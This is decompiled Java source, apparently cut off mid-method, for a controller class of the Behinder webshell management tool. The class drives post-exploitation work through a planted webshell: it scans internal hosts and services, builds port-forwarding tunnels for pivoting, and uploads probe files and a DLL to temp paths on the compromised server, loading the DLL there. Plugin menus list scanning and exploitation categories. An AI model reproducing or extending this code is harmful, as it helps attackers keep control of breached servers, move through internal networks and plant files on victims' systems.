/*
 * Decompiled with CFR 0.153-SNAPSHOT (d6f6758-dirty).
 */
package net.rebeyond.behinder.ui.controller;

import java.io.ByteArrayInputStream;
import java.net.MalformedURLException;
import java.net.URL;
import java.util.ArrayList;
import java.util.Base64;
import java.util.Collection;
import java.util.HashMap;
import java.util.HashSet;
import java.util.List;
import java.util.Map;
import java.util.Optional;
import java.util.Random;
import java.util.concurrent.ExecutionException;
import javafx.application.Platform;
import javafx.collections.FXCollections;
import javafx.collections.ObservableList;
import javafx.fxml.FXML;
import javafx.geometry.Insets;
import javafx.geometry.Pos;
import javafx.scene.Node;
import javafx.scene.control.Alert;
import javafx.scene.control.Button;
import javafx.scene.control.ButtonType;
import javafx.scene.control.ComboBox;
import javafx.scene.control.ContextMenu;
import javafx.scene.control.Label;
import javafx.scene.control.Menu;
import javafx.scene.control.MenuItem;
import javafx.scene.control.OverrunStyle;
import javafx.scene.control.RadioButton;
import javafx.scene.control.ScrollPane;
import javafx.scene.control.SeparatorMenuItem;
import javafx.scene.control.TabPane;
import javafx.scene.control.TableColumn;
import javafx.scene.control.TextArea;
import javafx.scene.control.TextField;
import javafx.scene.control.TextFormatter;
import javafx.scene.control.ToggleGroup;
import javafx.scene.control.Tooltip;
import javafx.scene.image.Image;
import javafx.scene.image.ImageView;
import javafx.scene.input.KeyCode;
import javafx.scene.layout.ColumnConstraints;
import javafx.scene.layout.FlowPane;
import javafx.scene.layout.GridPane;
import javafx.scene.layout.HBox;
import javafx.scene.layout.StackPane;
import javafx.scene.layout.VBox;
import javafx.stage.Window;
import javafx.util.converter.NumberStringConverter;
import net.rebeyond.behinder.core.Constants;
import net.rebeyond.behinder.core.IShellService;
import net.rebeyond.behinder.core.ShellService;
import net.rebeyond.behinder.dao.BShellDao;
import net.rebeyond.behinder.dao.HostDao;
import net.rebeyond.behinder.dao.PluginDao;
import net.rebeyond.behinder.dao.ServiceDao;
import net.rebeyond.behinder.dao.ShellManager;
import net.rebeyond.behinder.dao.TunnelDao;
import net.rebeyond.behinder.entity.AlreadyExistException;
import net.rebeyond.behinder.entity.BShell;
import net.rebeyond.behinder.entity.Host;
import net.rebeyond.behinder.entity.Plugin;
import net.rebeyond.behinder.entity.Service;
import net.rebeyond.behinder.entity.Tunnel;
import net.rebeyond.behinder.service.ConsoleService;
import net.rebeyond.behinder.service.PluginService;
import net.rebeyond.behinder.service.PluginTask;
import net.rebeyond.behinder.service.Task;
import net.rebeyond.behinder.service.TunnelService;
import net.rebeyond.behinder.service.callback.IPluginCallBack;
import net.rebeyond.behinder.service.callback.ITunnelCallBack;
import net.rebeyond.behinder.ui.controller.MainWindowController;
import net.rebeyond.behinder.ui.controller.PluginViewController;
import net.rebeyond.behinder.utils.Utils;
import org.json.JSONArray;
import org.json.JSONObject;

public class ParallelViewController {
    @FXML
    private FlowPane hostFlowPane;
    @FXML
    private FlowPane serviceFlowPane;
    @FXML
    private MenuItem addHostBtn;
    @FXML
    private MenuItem doScanBtn;
    @FXML
    private MenuItem fastServiceScanBtn;
    @FXML
    private MenuItem custServiceScanBtn;
    @FXML
    private RadioButton hostViewRadio;
    @FXML
    private RadioButton serviceViewRadio;
    @FXML
    private GridPane hostDetailGridPane;
    @FXML
    private GridPane hostListGridPane;
    @FXML
    private GridPane serviceListGridPane;
    @FXML
    private GridPane childMainWindow;
    @FXML
    private GridPane bShellConsoleGridPane;
    @FXML
    private FlowPane serviceDetailFlowPane;
    @FXML
    private FlowPane tunnelFlowPane;
    @FXML
    private FlowPane bShellFlowPane;
    @FXML
    private ScrollPane hostFlowScrollPane;
    @FXML
    private ScrollPane bShellScrollPane;
    @FXML
    private ScrollPane serviceDetailScrollPane;
    @FXML
    private Button returnListBtn;
    @FXML
    private TextField filterTxt;
    @FXML
    private StackPane bShellStackPane;
    @FXML
    private TextArea bShellConsoleTextArea;
    @FXML
    private TableColumn idCol;
    @FXML
    public MainWindowController childMainWindowController;
    private IShellService currentShellService;
    private IShellService currentConsoleShellService;
    private PluginService pluginService;
    private TunnelService tunnelService;
    private ConsoleService consoleService;
    private ShellManager shellManager;
    private JSONObject shellEntity;
    private List<Thread> workList;
    private List<Task> taskList;
    private Map<String, String> basicInfoMap;
    private Label statusLabel;
    private ContextMenu mainContextMenu;
    private ContextMenu hostContextMenu;
    private ContextMenu serviceContextMenu;
    private ContextMenu bShellContextMenu;
    private ContextMenu tunnelItemContextMenu;
    private ContextMenu tunnelViewContextMenu;
    private PluginViewController pluginViewController;
    private int shellID;
    private HostDao hostDao = new HostDao();
    private ServiceDao serviceDao = new ServiceDao();
    private TunnelDao tunnelDao = new TunnelDao();
    private BShellDao bShellDao = new BShellDao();
    private PluginDao pluginDao = new PluginDao();
    private String defautThreadSize = "500";
    private String probeFilePath = "/tmp/probes.ser";
    private boolean waitReverse;
    private String listenPort;

    public void init(IShellService shellService, PluginViewController pluginViewController, PluginService pluginService, List<Thread> workList, List<Task> taskList, Label statusLabel, ShellManager shellManager, Map<String, String> basicInfoMap) {
        this.currentShellService = shellService;
        this.pluginViewController = pluginViewController;
        this.pluginService = pluginService;
        this.shellEntity = shellService.getShellEntity();
        this.shellID = this.shellEntity.getInt("id");
        this.shellManager = shellManager;
        this.workList = workList;
        this.taskList = taskList;
        this.basicInfoMap = basicInfoMap;
        this.statusLabel = statusLabel;
        this.tunnelService = new TunnelService(this.currentShellService, this.workList, this.prepareCallBack());
        this.consoleService = new ConsoleService(this.currentShellService, this.shellEntity, this.workList);
        try {
            this.initParaView();
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    private ITunnelCallBack prepareCallBack() {
        ITunnelCallBack callBack = new ITunnelCallBack(){

            @Override
            public void onInfo(String message) {
                Platform.runLater(() -> ParallelViewController.this.statusLabel.setText(message));
            }

            @Override
            public void onError(String message) {
                Platform.runLater(() -> ParallelViewController.this.statusLabel.setText(message));
            }
        };
        return callBack;
    }

    private void switchAssetPane(String show) {
        if (show.equals("list")) {
            this.hostListGridPane.setOpacity(1.0);
            this.hostDetailGridPane.setOpacity(0.0);
            this.hostListGridPane.toFront();
        } else if (show.equals("detail")) {
            this.hostListGridPane.setOpacity(0.0);
            this.hostDetailGridPane.setOpacity(1.0);
            this.hostDetailGridPane.toFront();
        }
    }

    private void switchHostPane(String show) {
        if (show.equals("host")) {
            this.hostFlowScrollPane.setOpacity(1.0);
            this.serviceListGridPane.setOpacity(0.0);
            this.hostFlowScrollPane.toFront();
        } else if (show.equals("service")) {
            this.hostFlowScrollPane.setOpacity(0.0);
            this.serviceListGridPane.setOpacity(1.0);
            this.serviceListGridPane.toFront();
        }
    }

    private void switchBShellPane(String show) {
        if (show.equals("console")) {
            this.childMainWindow.setOpacity(0.0);
            this.bShellConsoleGridPane.setOpacity(1.0);
            this.bShellConsoleGridPane.toFront();
        } else if (show.equals("gui")) {
            this.bShellConsoleGridPane.setOpacity(0.0);
            this.childMainWindow.setOpacity(1.0);
            this.childMainWindow.toFront();
        }
    }

    private void refreshScanResult() {
    }

    private void addHosts(String[] ips) {
    }

    private void initProbeFilePath() {
        String osInfo = this.basicInfoMap.get("osInfo");
        this.probeFilePath = Utils.getOSType(osInfo) == Constants.OS_TYPE_WINDOWS ? "c:/windows/temp/" + Utils.getRandomString(5) : "/tmp/" + Utils.getRandomString(5);
    }

    private void clearHosts() {
        this.hostFlowPane.getChildren().clear();
        try {
            this.hostDao.deleteHostByShellId(this.shellID);
        } catch (Exception exception) {
            exception.printStackTrace();
        }
    }

    private void clearServices() {
        this.serviceFlowPane.getChildren().clear();
        try {
            this.serviceDao.deleteServiceByShellId(this.shellID);
        } catch (Exception exception) {
            exception.printStackTrace();
        }
    }

    private void deleteTunnelBox(Tunnel tunnel) {
        for (Node box : this.tunnelFlowPane.getChildren()) {
            if (box.getUserData() != tunnel) continue;
            this.tunnelFlowPane.getChildren().remove(box);
            return;
        }
    }

    private void closeTunnel(Tunnel tunnel) {
        String targetIp = tunnel.getTargetIp();
        String targetPort = tunnel.getTargetPort();
        String remoteIp = tunnel.getRemoteIp();
        String remotePort = tunnel.getRemotePort();
        tunnel.setStatus(Constants.TUNNEL_STATUS_DEAD);
        try {
            this.tunnelDao.updateStatus(this.shellID, tunnel);
            this.tunnelService.stoplocalPortMap(remotePort, targetIp, targetPort);
            this.statusLabel.setText("\u96a7\u9053\u5df2\u5173\u95ed\u3002");
            this.updateTunnelBox(tunnel);
        } catch (Exception exception) {
            exception.printStackTrace();
        }
    }

    private void openTunnel(Tunnel tunnel) {
        String targetIp = tunnel.getTargetIp();
        String targetPort = tunnel.getTargetPort();
        String remoteIp = tunnel.getRemoteIp();
        String remotePort = tunnel.getRemotePort();
        try {
            tunnel.setStatus(Constants.TUNNEL_STATUS_ALIVE);
            this.tunnelDao.updateStatus(this.shellID, tunnel);
            int type = tunnel.getType();
            if (type == Constants.TUNNEL_TYPE_PORTMAP_LOCAL) {
                this.tunnelService.createLocalPortMap(remoteIp, remotePort, targetIp, targetPort);
            } else if (type == Constants.TUNNEL_TYPE_PORTMAP_REMOTE) {
                this.tunnelService.createRemotePortMap(remoteIp, remotePort, targetIp, targetPort);
            }
            this.updateTunnelBox(tunnel);
        } catch (Exception exception) {
            exception.printStackTrace();
        }
    }

    private void deleteTunnel(Tunnel tunnel) {
        try {
            String targetIp = tunnel.getTargetIp();
            String targetPort = tunnel.getTargetPort();
            String remotePort = tunnel.getRemotePort();
            this.tunnelService.stoplocalPortMap(remotePort, targetIp, targetPort);
            this.tunnelDao.delete(this.shellID, tunnel);
            this.deleteTunnelBox(tunnel);
            this.statusLabel.setText("\u96a7\u9053\u5df2\u5220\u9664\u3002");
        } catch (Exception exception) {
            exception.printStackTrace();
        }
    }

    private void initTunnelContextMenu() {
        ContextMenu cm = new ContextMenu();
        MenuItem toggleBtn = new MenuItem("\u5173\u95ed\u96a7\u9053");
        toggleBtn.setOnAction(event -> {
            Tunnel tunnel = (Tunnel)cm.getUserData();
            String targetIp = tunnel.getTargetIp();
            String targetPort = tunnel.getTargetPort();
            String remoteIp = tunnel.getRemoteIp();
            String remotePort = tunnel.getRemotePort();
            String action = toggleBtn.getUserData().toString();
            if (action.equals("close")) {
                this.closeTunnel(tunnel);
            } else if (action.equals("open")) {
                this.openTunnel(tunnel);
            }
        });
        MenuItem delBtn = new MenuItem("\u5220\u9664\u96a7\u9053");
        delBtn.setOnAction(event -> {
            Tunnel tunnel = (Tunnel)cm.getUserData();
            this.deleteTunnel(tunnel);
        });
        MenuItem cloneBtn = new MenuItem("\u514b\u9686\u96a7\u9053\u2026\u2026");
        cloneBtn.setOnAction(event -> {
            Tunnel tunnel = (Tunnel)cm.getUserData();
            String remotePort = Utils.showInputBox("\u8f93\u5165", "\u8bf7\u8f93\u5165\u9700\u8981\u6620\u5c04\u5230\u7684\u65b0\u7aef\u53e3\u53f7", "\u7aef\u53e3\uff1a", "");
            if (remotePort == null || remotePort.equals("")) {
                return;
            }
            String targetIp = tunnel.getTargetIp();
            String targetPort = tunnel.getTargetPort();
            String remoteIp = tunnel.getRemoteIp();
            int type = tunnel.getType();
            if (type == Constants.TUNNEL_TYPE_PORTMAP_LOCAL) {
                this.tunnelService.createLocalPortMap(remoteIp, remotePort, targetIp, targetPort);
            } else if (type == Constants.TUNNEL_TYPE_PORTMAP_REMOTE) {
                this.tunnelService.createRemotePortMap(remoteIp, remotePort, targetIp, targetPort);
            }
            Tunnel newTunnel = new Tunnel();
            newTunnel.setShellId(this.shellID);
            newTunnel.setStatus(Constants.TUNNEL_STATUS_ALIVE);
            newTunnel.setTargetIp(targetIp);
            newTunnel.setTargetPort(targetPort);
            newTunnel.setRemoteIp(remoteIp);
            newTunnel.setRemotePort(remotePort);
            newTunnel.setType(tunnel.getType());
            try {
                this.addTunnel(newTunnel);
                this.statusLabel.setText("\u96a7\u9053\u514b\u9686\u6210\u529f\u3002");
            } catch (Exception exception) {
                exception.printStackTrace();
            }
        });
        MenuItem reOpenBtn = new MenuItem("\u6362\u7aef\u53e3\u91cd\u5efa\u2026\u2026");
        reOpenBtn.setOnAction(event -> {
            Tunnel tunnel = (Tunnel)cm.getUserData();
            String remotePort = Utils.showInputBox("\u8f93\u5165", "\u8bf7\u8f93\u5165\u9700\u8981\u6620\u5c04\u5230\u7684\u65b0\u7aef\u53e3\u53f7", "\u7aef\u53e3\uff1a", "");
            if (remotePort == null || remotePort.equals("")) {
                return;
            }
            try {
                String targetIp = tunnel.getTargetIp();
                String targetPort = tunnel.getTargetPort();
                String remoteIp = tunnel.getRemoteIp();
                String oldRemotePort = tunnel.getRemotePort();
                this.tunnelService.stoplocalPortMap(oldRemotePort, targetIp, targetPort);
                tunnel = this.tunnelDao.findTunnelByShellIdAndTunnel(this.shellID, tunnel);
                this.tunnelDao.updateRemotePort(tunnel.getId(), remotePort);
                tunnel.setRemotePort(remotePort);
                int type = tunnel.getType();
                if (type == Constants.TUNNEL_TYPE_PORTMAP_LOCAL) {
                    this.tunnelService.createLocalPortMap(remoteIp, remotePort, targetIp, targetPort);
                } else if (type == Constants.TUNNEL_TYPE_PORTMAP_REMOTE) {
                    this.tunnelService.createRemotePortMap(remoteIp, remotePort, targetIp, targetPort);
                }
                this.updateTunnelBox(tunnel);
            } catch (Exception exception) {
                exception.printStackTrace();
            }
        });
        cm.getItems().addAll((MenuItem[])new MenuItem[]{toggleBtn, delBtn, cloneBtn, reOpenBtn});
        this.tunnelItemContextMenu = cm;
        this.tunnelViewContextMenu = new ContextMenu();
        MenuItem refreshBtn = new MenuItem("\u5237\u65b0");
        refreshBtn.setOnAction(event -> {
            this.tunnelFlowPane.getChildren().clear();
            this.refreshTunnelFlowView();
        });
        MenuItem closeAllBtn = new MenuItem("\u5168\u90e8\u5173\u95ed");
        closeAllBtn.setOnAction(event -> {
            for (Node tunnelBox : this.tunnelFlowPane.getChildren()) {
                Tunnel tunnel = (Tunnel)tunnelBox.getUserData();
                this.closeTunnel(tunnel);
            }
        });
        MenuItem openAllBtn = new MenuItem("\u5168\u90e8\u6253\u5f00");
        openAllBtn.setOnAction(event -> {
            for (Node tunnelBox : this.tunnelFlowPane.getChildren()) {
                Tunnel tunnel = (Tunnel)tunnelBox.getUserData();
                this.openTunnel(tunnel);
            }
        });
        MenuItem clearBtn = new MenuItem("\u6e05\u7a7a\u96a7\u9053");
        clearBtn.setOnAction(event -> {
            Optional<ButtonType> buttonType = Utils.showConfirmMessage("\u63d0\u793a", "\u786e\u8ba4\u6e05\u7a7a\u6240\u6709\u96a7\u9053\uff1f");
            if (buttonType.get() != ButtonType.OK) {
                return;
            }
            try {
                this.tunnelDao.deleteByShellId(this.shellID);
                this.tunnelFlowPane.getChildren().clear();
                this.statusLabel.setText("\u96a7\u9053\u5df2\u6e05\u7a7a\u3002");
            } catch (Exception e) {
                this.statusLabel.setText("\u96a7\u9053\u6e05\u7a7a\u5931\u8d25");
            }
        });
        this.tunnelViewContextMenu.getItems().addAll((MenuItem[])new MenuItem[]{refreshBtn, closeAllBtn, openAllBtn, clearBtn});
        this.tunnelFlowPane.setOnContextMenuRequested(event -> this.tunnelViewContextMenu.show(this.tunnelFlowPane.getScene().getWindow(), event.getScreenX(), event.getScreenY()));
    }

    private void refreshAllHosts(String ips) {
        this.scanAliveHosts(ips, true);
    }

    private void scanAliveHosts(String ips, boolean needClear) {
        if (needClear) {
            this.clearServices();
            this.clearHosts();
        }
        JSONObject paramObj = new JSONObject();
        paramObj.put("ipList", ips);
        paramObj.put("threadSize", "20");
        final PluginTask scanAliveHostTask = new PluginTask("\u4e3b\u673a\u626b\u63cf", paramObj);
        IPluginCallBack callBack = new IPluginCallBack(){

            @Override
            public void onSuccess(String status, String message) {
                try {
                    JSONObject resultObj;
                    while ((resultObj = ParallelViewController.this.pluginService.getTaskResultSync("CheckAlive")).get("status").equals("success")) {
                        Platform.runLater(() -> ParallelViewController.this.statusLabel.setText("\u6b63\u5728\u626b\u63cf\u5b58\u6d3b\u4e3b\u673a\u2026\u2026"));
                        JSONObject msgObj = resultObj.getJSONObject("msg");
                        String running = msgObj.getString("running");
                        String result = msgObj.getString("result");
                        if (msgObj.has("progress")) {
                            int progress = Integer.parseInt(msgObj.getString("progress"));
                            scanAliveHostTask.update(progress);
                        }
                        for (String ip : result.split(",")) {
                            if (ip.trim().equals("")) continue;
                            Platform.runLater(() -> {
                                block2: {
                                    try {
                                        ParallelViewController.this.addHost(ip);
                                        ParallelViewController.this.statusLabel.setText("\u6b63\u5728\u626b\u63cf\u5b58\u6d3b\u4e3b\u673a\u2026\u2026\u53d1\u73b0\u4e3b\u673a\uff1a" + ip);
                                    } catch (Exception exception) {
                                        exception.printStackTrace();
                                        if (exception instanceof AlreadyExistException) break block2;
                                        exception.printStackTrace();
                                        ParallelViewController.this.statusLabel.setText("\u4e3b\u673a:" + ip + "\u6dfb\u52a0\u5931\u8d25\u3002");
                                    }
                                }
                            });
                        }
                        if (running.equals("false")) {
                            scanAliveHostTask.update(1);
                            ParallelViewController.this.taskList.remove(scanAliveHostTask);
                            Platform.runLater(() -> ParallelViewController.this.statusLabel.setText("\u6b63\u5728\u626b\u63cf\u5b58\u6d3b\u4e3b\u673a\u2026\u2026\u626b\u63cf\u5b8c\u6210\u3002"));
                            break;
                        }
                        Thread.sleep(4000L);
                    }
                } catch (ExecutionException e) {
                    e.printStackTrace();
                } catch (InterruptedException e) {
                    e.printStackTrace();
                }
            }

            @Override
            public void onFail(String message) {
                Platform.runLater(() -> ParallelViewController.this.statusLabel.setText("fail"));
            }
        };
        try {
            this.pluginService.sendTask("CheckAlive", paramObj.toString(), callBack);
            this.statusLabel.setText("\u6b63\u5728\u626b\u63cf\u5b58\u6d3b\u4e3b\u673a\u2026\u2026");
            this.taskList.add(scanAliveHostTask);
        } catch (Exception exception) {
            exception.printStackTrace();
        }
    }

    private void scanService(final String hostList, final String portList, final String threadSize) {
        final JSONObject paramObj = new JSONObject();
        paramObj.put("hostList", hostList);
        paramObj.put("portList", portList);
        paramObj.put("probeFilePath", this.probeFilePath);
        paramObj.put("threadSize", threadSize);
        final PluginTask serviceScanTask = new PluginTask("ServiceScan", paramObj);
        final IPluginCallBack callBack = new IPluginCallBack(){

            @Override
            public void onSuccess(String status, String message) {
                Platform.runLater(() -> ParallelViewController.this.statusLabel.setText("\u6b63\u5728\u8fdb\u884c\u670d\u52a1\u8bc6\u522b\u2026\u2026"));
                try {
                    JSONObject resultObj;
                    while ((resultObj = ParallelViewController.this.pluginService.getTaskResultSync("ServiceScan")).get("status").equals("success")) {
                        String result;
                        JSONObject msgObj = resultObj.getJSONObject("msg");
                        String running = msgObj.getString("running");
                        if (msgObj.has("error")) {
                            Platform.runLater(() -> ParallelViewController.this.statusLabel.setText("\u6b63\u5728\u4e0a\u4f20\u670d\u52a1\u8bc6\u522b\u6307\u7eb9\u2026\u2026"));
                            try {
                                ParallelViewController.this.currentShellService.uploadFile(ParallelViewController.this.probeFilePath, Utils.getResourceData("net/rebeyond/behinder/resource/probes.ser"), true);
                                ParallelViewController.this.scanService(hostList, portList, threadSize);
                            } catch (Exception exception) {
                                exception.printStackTrace();
                            }
                            Platform.runLater(() -> ParallelViewController.this.statusLabel.setText("\u670d\u52a1\u8bc6\u522b\u6307\u7eb9\u4e0a\u4f20\u5b8c\u6210\u3002"));
                            return;
                        }
                        if (msgObj.has("progress")) {
                            int progress = Integer.parseInt(msgObj.getString("progress"));
                            serviceScanTask.update(progress);
                        }
                        if ((result = msgObj.getString("result")).trim().equals("")) {
                            Thread.sleep(5000L);
                            continue;
                        }
                        JSONArray serviceArr = new JSONArray(result);
                        Platform.runLater(() -> ParallelViewController.this.statusLabel.setText("\u6b63\u5728\u8fdb\u884c\u670d\u52a1\u8bc6\u522b\u2026\u2026\u53d1\u73b0\u670d\u52a1\u6570\u91cf\uff1a" + serviceArr.length()));
                        for (int i = 0; i < serviceArr.length(); ++i) {
                            try {
                                JSONObject serviceObj = serviceArr.getJSONObject(i);
                                ParallelViewController.this.decodeEntity(serviceObj);
                                String ip = serviceObj.getString("host");
                                String port = serviceObj.getString("port");
                                String name = serviceObj.optString("service", "unknown");
                                String version2 = serviceObj.optString("version", "");
                                String banner = serviceObj.optString("banner", "");
                                Platform.runLater(() -> {
                                    try {
                                        ParallelViewController.this.addService(ip, port, name, version2, banner);
                                    } catch (Exception e) {
                                        e.printStackTrace();
                                    }
                                });
                                continue;
                            } catch (Exception exception) {
                                exception.printStackTrace();
                            }
                        }
                        if (running.equals("false")) {
                            serviceScanTask.update(1);
                            Platform.runLater(() -> ParallelViewController.this.statusLabel.setText("\u6b63\u5728\u8fdb\u884c\u670d\u52a1\u8bc6\u522b\u2026\u2026\u626b\u63cf\u5b8c\u6210\u3002"));
                            break;
                        }
                        Thread.sleep(4000L);
                    }
                } catch (Exception e) {
                    e.printStackTrace();
                }
            }

            @Override
            public void onFail(String message) {
                Platform.runLater(() -> ParallelViewController.this.statusLabel.setText(message));
            }
        };
        this.statusLabel.setText("\u6b63\u5728\u51c6\u5907\u670d\u52a1\u8bc6\u522b\u6307\u7eb9\u2026\u2026");
        Runnable runner = new Runnable(){

            @Override
            public void run() {
                try {
                    JSONObject checkExistObj = ParallelViewController.this.currentShellService.checkFileExist(ParallelViewController.this.probeFilePath);
                    if (!checkExistObj.getString("status").equals("success")) {
                        if (ParallelViewController.this.shellEntity.getString("type").equals("jsp")) {
                            ParallelViewController.this.currentShellService.uploadFile(ParallelViewController.this.probeFilePath, Utils.getResourceData("net/rebeyond/behinder/resource/probes.ser"), true);
                        } else {
                            ParallelViewController.this.currentShellService.uploadFile(ParallelViewController.this.probeFilePath, Utils.getResourceData("net/rebeyond/behinder/resource/probes.json"), true);
                        }
                    }
                    if (ParallelViewController.this.shellEntity.getString("type").equals("aspx") && !ParallelViewController.this.currentShellService.checkClassExist("Newtonsoft.Json")) {
                        String targetDllPath = "c:/windows/temp/" + Utils.getRandomString(5);
                        ParallelViewController.this.currentShellService.uploadFile(targetDllPath, Utils.getResourceData("net/rebeyond/behinder/resource/driver/Newtonsoft.Json.dll"), false);
                        Thread.sleep(2000L);
                        ParallelViewController.this.currentShellService.loadJar(targetDllPath);
                    }
                    ParallelViewController.this.pluginService.sendTask("ServiceScan", paramObj.toString(), callBack);
                    ParallelViewController.this.taskList.add(serviceScanTask);
                } catch (Exception exception) {
                    exception.printStackTrace();
                }
            }
        };
        new Thread(runner).start();
    }

    private void expandHost(String ip) throws Exception {
        Host host = this.hostDao.findHostByShellIdAndIp(this.shellID, ip);
        this.fillHostDetail(host);
        this.loadServices(host);
    }

    private void fillServiceGroup(List<Service> serviceList) {
        HashMap<String, Integer> servicePortGroup = new HashMap<String, Integer>();
        HashMap<String, Integer> serviceNameGroup = new HashMap<String, Integer>();
        for (Service service : serviceList) {
            int oldNum;
            String port = service.getPort() + "";
            String name = service.getName();
            if (servicePortGroup.containsKey(port)) {
                oldNum = (Integer)servicePortGroup.get(port);
                servicePortGroup.put(port, oldNum + 1);
            } else {
                servicePortGroup.put(port, 1);
            }
            if (serviceNameGroup.containsKey(name)) {
                oldNum = (Integer)serviceNameGroup.get(name);
                serviceNameGroup.put(name, oldNum + 1);
                continue;
            }
            serviceNameGroup.put(name, 1);
        }
        this.fillServiceGroup(servicePortGroup, serviceNameGroup);
    }

    private void loadServices(Host host) throws Exception {
        List<Service> serviceList = this.serviceDao.findServiceByHostId(host.getId());
        this.clearServiceDetailBox();
        for (Service service : serviceList) {
            this.fillServiceBriefList(service);
            this.addServiceDetailBox(service, this.serviceDetailFlowPane, false);
        }
    }

    private void fillServiceBriefList(Service service) {
        VBox serviceBriefBox = (VBox)((ScrollPane)this.hostDetailGridPane.getChildren().get(3)).getContent();
        serviceBriefBox.setAlignment(Pos.TOP_LEFT);
        serviceBriefBox.setPadding(new Insets(10.0));
        Label portItem = new Label();
        portItem.setStyle("-fx-text-fill:#00ff00");
        portItem.setPrefHeight(20.0);
        portItem.setText(service.getPort() + "       " + service.getName());
        portItem.hoverProperty().addListener((observable2, oldValue, newValue) -> {
            if (newValue.booleanValue()) {
                this.setLabelBackground(portItem);
            } else {
                this.removeLabelBackground(portItem);
            }
        });
        portItem.setOnMouseClicked(event -> this.scrollToService(service));
        serviceBriefBox.getChildren().add(portItem);
    }

    private void fillServiceGroup(Map<String, Integer> servicePortGroup, Map<String, Integer> serviceNameGroup) {
        VBox servicePortGroupBox = (VBox)((ScrollPane)this.serviceListGridPane.getChildren().get(2)).getContent();
        servicePortGroupBox.getChildren().clear();
        servicePortGroupBox.setAlignment(Pos.TOP_LEFT);
        servicePortGroupBox.setPadding(new Insets(10.0));
        for (String key : servicePortGroup.keySet()) {
            Label portItem = new Label();
            portItem.setStyle("-fx-text-fill:#00ff00");
            portItem.setPrefHeight(20.0);
            portItem.setText(key + "       " + servicePortGroup.get(key));
            portItem.hoverProperty().addListener((observable2, oldValue, newValue) -> {
                if (newValue.booleanValue()) {
                    this.setLabelBackground(portItem);
                } else {
                    this.removeLabelBackground(portItem);
                }
            });
            servicePortGroupBox.getChildren().add(portItem);
        }
        VBox serviceNameGroupBox = (VBox)((ScrollPane)this.serviceListGridPane.getChildren().get(1)).getContent();
        serviceNameGroupBox.getChildren().clear();
        serviceNameGroupBox.setAlignment(Pos.TOP_LEFT);
        serviceNameGroupBox.setPadding(new Insets(10.0));
        for (String key : serviceNameGroup.keySet()) {
            Label portItem = new Label();
            portItem.setStyle("-fx-text-fill:#00ff00");
            portItem.setPrefHeight(20.0);
            portItem.setText(key + "       " + serviceNameGroup.get(key));
            portItem.hoverProperty().addListener((observable2, oldValue, newValue) -> {
                if (newValue.booleanValue()) {
                    this.setLabelBackground(portItem);
                } else {
                    this.removeLabelBackground(portItem);
                }
            });
            serviceNameGroupBox.getChildren().add(portItem);
        }
    }

    private void clearServiceDetailBox() {
        this.serviceDetailFlowPane.getChildren().clear();
        VBox serviceBriefBox = (VBox)((ScrollPane)this.hostDetailGridPane.getChildren().get(3)).getContent();
        serviceBriefBox.getChildren().clear();
    }

    private void scrollToService(Service service) {
        ObservableList<Node> serviceBoxList = this.serviceDetailFlowPane.getChildren();
        for (Node node : serviceBoxList) {
            VBox serviceBox = (VBox)node;
            if (((Integer)serviceBox.getUserData()).intValue() != service.getId()) continue;
            ParallelViewController.ensureVisible(this.serviceDetailScrollPane, node);
        }
    }

    private static void ensureVisible(ScrollPane pane, Node node) {
        double height = pane.getContent().getBoundsInLocal().getHeight();
        double y = node.getBoundsInParent().getMaxY();
        if (node.getBoundsInParent().getMinY() == 0.0) {
            y = 0.0;
        }
        pane.setVvalue(y / height);
        node.requestFocus();
    }

    private void loadHosts() throws Exception {
        this.hostFlowPane.getChildren().clear();
        this.loadLocalHost();
        List<Host> hostList = this.hostDao.findHostByShellId(this.shellID);
        for (Host host : hostList) {
            this.addHostBox(host.getIp());
        }
    }

    private void loadHosts(List<Host> hostList) throws Exception {
        this.hostFlowPane.getChildren().clear();
        for (Host host : hostList) {
            this.addHostBox(host.getIp());
        }
    }

    private void loadServices() throws Exception {
        this.serviceFlowPane.getChildren().clear();
        List<Service> serviceList = this.serviceDao.findServiceByShellId(this.shellID);
        for (Service service : serviceList) {
            this.addServiceDetailBox(service, this.serviceFlowPane, true);
        }
        this.fillServiceGroup(serviceList);
    }

    private void loadServices(List<Service> serviceList) throws Exception {
        this.serviceFlowPane.getChildren().clear();
        for (Service service : serviceList) {
            this.addServiceDetailBox(service, this.serviceFlowPane, true);
        }
        this.fillServiceGroup(serviceList);
    }

    private void loadLocalHost() {
        String[] localIpArr;
        for (String ip : localIpArr = this.getLocalIpArr()) {
            try {
                this.addHost(ip);
            } catch (Exception exception) {
                // empty catch block
            }
        }
    }

    private JSONArray loadPluginList() {
        JSONArray pluginArr = new JSONArray();
        JSONObject pluginScan = new JSONObject();
        pluginScan.put("name", "\u626b\u63cf\u7c7b");
        pluginScan.put("leaf", "false");
        JSONArray pluginScanArr = new JSONArray();
        pluginScan.put("children", pluginScanArr);
        JSONObject pluginExploit = new JSONObject();
        pluginExploit.put("name", "\u5229\u7528\u7c7b");
        pluginExploit.put("leaf", "false");
        JSONArray pluginExploitArr = new JSONArray();
        pluginExploit.put("children", pluginExploitArr);
        JSONObject pluginTool = new JSONObject();
        pluginTool.put("name", "\u5de5\u5177\u7c7b");
        pluginTool.put("leaf", "false");
        JSONArray pluginToolArr = new JSONArray();
        pluginTool.put("children", pluginToolArr);
        JSONObject pluginOther = new JSONObject();
        pluginOther.put("name", "\u5176\u4ed6\u7c7b");
        pluginOther.put("leaf", "false");
        JSONArray pluginOtherArr = new JSONArray();
        pluginOther.put("children", pluginOtherArr);
        pluginArr.put(Constants.PLUGIN_TYPE_SCAN, pluginScan);
        pluginArr.put(Constants.PLUGIN_TYPE_EXPLOIT, pluginExploit);
        pluginArr.put(Constants.PLUGIN_TYPE_TOOL, pluginTool);
        pluginArr.put(Constants.PLUGIN_TYPE_OTHER, pluginOther);
        try {
            List<Plugin> pluginList = this.pluginDao.findAllPlugins();
            for (Plugin plugin : pluginList) {
                int type = plugin.getType();
                JSONArray children = pluginArr.getJSONObject(type).getJSONArray("children");
                children.put(plugin);
            }
        } catch (Exception exception) {
            exception.printStackTrace();
            this.statusLabel.setText("\u63d2\u4ef6\u5217\u8868\u521d\u59cb\u5316\u5931\u8d25\u3002");
        }
        return pluginArr;
    }

    private void initParaView() throws Exception {
        this.loadHosts();
        this.loadServices();
        this.switchHostPane("host");
        this.initHostDetail();
        this.initMainContextMenu();
        this.initTunnelContextMenu();
        this.initServiceDetailContextMenu();
        this.initProbeFilePath();
        this.initTunnelFlowView();
        this.initBShellView();
        ToggleGroup group2 = new ToggleGroup();
        this.hostViewRadio.setToggleGroup(group2);
